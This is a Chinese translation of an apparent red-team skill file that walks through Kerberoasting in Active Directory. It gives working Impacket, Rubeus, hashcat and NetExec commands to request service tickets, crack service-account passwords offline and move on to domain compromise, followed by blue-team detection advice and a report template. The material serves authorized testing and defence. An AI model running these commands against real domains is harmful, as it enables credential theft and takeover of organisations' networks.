---
name: kerberoasting-active-directory
title: Kerberoasting 攻击 Active Directory
description: 执行 Kerberoasting 攻击，从 Active Directory 提取服务主体名称（SPN）票据哈希并离线破解。这使拥有任意有效域凭据的攻击者能够通过获取高权限服务账号的明文密码来提升权限。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [active-directory, kerberos, kerberoasting, impacket, red-teaming, spn]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/credential-access/kerberoasting-active-directory/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Kerberoasting 攻击 Active Directory

## 使用场景
- 当你已攻陷任意标准、非特权 Active Directory 用户账号并需要提升权限时。
- 当你想针对服务账号时 —— 这些账号往往密码薄弱、权限很高（例如 Domain Admin），且密码很少过期。
- 当你想在不于域控上执行代码的情况下开展隐蔽攻击时，因为请求服务票据（TGS）是 AD 的正常功能。


## 前置条件
- 目标环境的授权范围与交战规则
- 攻击/分析平台上已安装适当的工具
- 理解目标技术栈与架构
- 已备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：识别服务主体名称（SPN）

```text
# 概念：在 Windows 域中，服务（如 SQL Server、IIS、Exchange）以特定的用户
# 账号运行。这些账号与 SPN 关联。
# 要访问某个服务，任何用户都可以向域控请求该 SPN 的票据授予服务（TGS）票据。
# TGS 使用服务账号的密码哈希加密。

# Kerberoasting 利用的事实是：任何域用户都可以为任何 SPN 请求 TGS。
```

### 阶段 2：请求并提取 TGS 票据

```bash
# 使用 Impacket（在 Kali Linux/攻击机上进行）
# 假设你已攻陷标准用户 'Bob'，密码为 'Welcome123!'

# 1. 识别可进行 Kerberoasting 的账号并请求其 TGS 哈希
impacket-GetUserSPNs -request -dc-ip 10.0.0.5 'corp.local/Bob:Welcome123!' -outputfile hashes.txt

# 使用 Rubeus（从已攻陷的 Windows 端点）
# 在 Bob 的上下文中从命令提示符运行（例如 Cobalt Strike beacon）
Rubeus.exe kerberoast /outfile:hashes.txt
```

### 阶段 3：离线破解

```bash
# 概念：提取出的 TGS 票据使用服务账号的 NTLM 哈希加密（通常为 RC4 加密）。
# 你可以使用 Hashcat 离线破解这些哈希，不会产生任何网络流量或账号锁定。

# 1. 使用 Hashcat 配合字典（例如 rockyou.txt）破解哈希
# 哈希类型 13100 对应 Kerberos 5 TGS-REP etype 23（RC4）
hashcat -m 13100 hashes.txt /usr/share/wordlists/rockyou.txt -O

# 2. 查看破解出的密码
# 如果在字典中找到匹配，Hashcat 会输出明文密码。
# 例如：svc_sqluser:Password2023!
```

### 阶段 4：权限提升

```bash
# 概念：服务账号常常拥有过高的权限。一旦破解成功，即可使用
# 明文密码进行认证并横向移动。

# 1. 使用 NetExec（nxc）/ CrackMapExec 验证凭据并检查权限
nxc smb 10.0.0.0/24 -u svc_sqluser -p 'Password2023!' --local-auth

# 2. 如果该服务账号是 Domain Admin，则继续实施完全的域攻陷（例如 DCSync）。
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[攻陷标准用户账号] --> B[使用 Impacket/Rubeus 为 SPN 请求 TGS]
    B --> C{是否存在带 SPN 的账号？}
    C -->|是| D[提取 RC4/AES 加密的 TGS 哈希]
    C -->|否| E[无法进行 Kerberoasting。尝试 AS-REP Roasting 或 BloodHound 映射]
    D --> F[通过 Hashcat 离线破解哈希]
    F --> G{哈希是否破解成功？}
    G -->|是| H[使用明文密码进行权限提升与横向移动]
    G -->|否| I[尝试自定义字典、基于规则的破解，或转向其他攻击向量]
```

## 🔵 蓝队检测与防御
- **强服务账号密码**：最有效的缓解措施是确保所有服务账号使用高度复杂、随机生成的至少 25 个字符的密码。尽可能使用托管服务账号（gMSA），因为 AD 会自动每 30 天轮换其高度复杂的 120 字符密码。
- **强制 AES 加密**：RC4（加密类型 23）比 AES（加密类型 18 或 17）明显更容易破解。对所有 Kerberos 认证强制使用 AES-256，并通过组策略在整个域中禁用 RC4。
- **监控异常 TGS 请求**：监控事件 ID 4769（请求了 Kerberos 服务票据）。特别关注在短时间内来自单个用户账号的大量 RC4 加密 TGS 请求（票据加密类型 `0x17`），这表明存在 Rubeus 或 GetUserSPNs 之类的自动化 Kerberoasting 工具。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| SPN | 服务主体名称（Service Principal Name）。服务实例的唯一标识符，Kerberos 用它把服务实例与服务登录账号关联起来。 |
| TGS | 票据授予服务票据（Ticket Granting Service ticket）。用户向 DC 请求的票据，使用目标服务账号的密码哈希加密，用于访问该服务。 |
| RC4 | 一种较弱的流密码（etype 23），历史上用于 Active Directory 中的 Kerberos 加密。如果底层密码薄弱，很容易被暴力破解。 |


## 输出格式
```
Kerberoasting Active Directory —— 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Mitre ATT&CK：[窃取或伪造 Kerberos 票据：Kerberoasting](https://attack.mitre.org/techniques/T1558/003/)
- Impacket：[GetUserSPNs.py](https://github.com/fortra/impacket/blob/master/examples/GetUserSPNs.py)
- Harmj0y：[无需 Mimikatz 的 Kerberoasting](https://www.harmj0y.net/blog/powershell/kerberoasting-without-mimikatz/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/credential-access/kerberoasting-active-directory/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
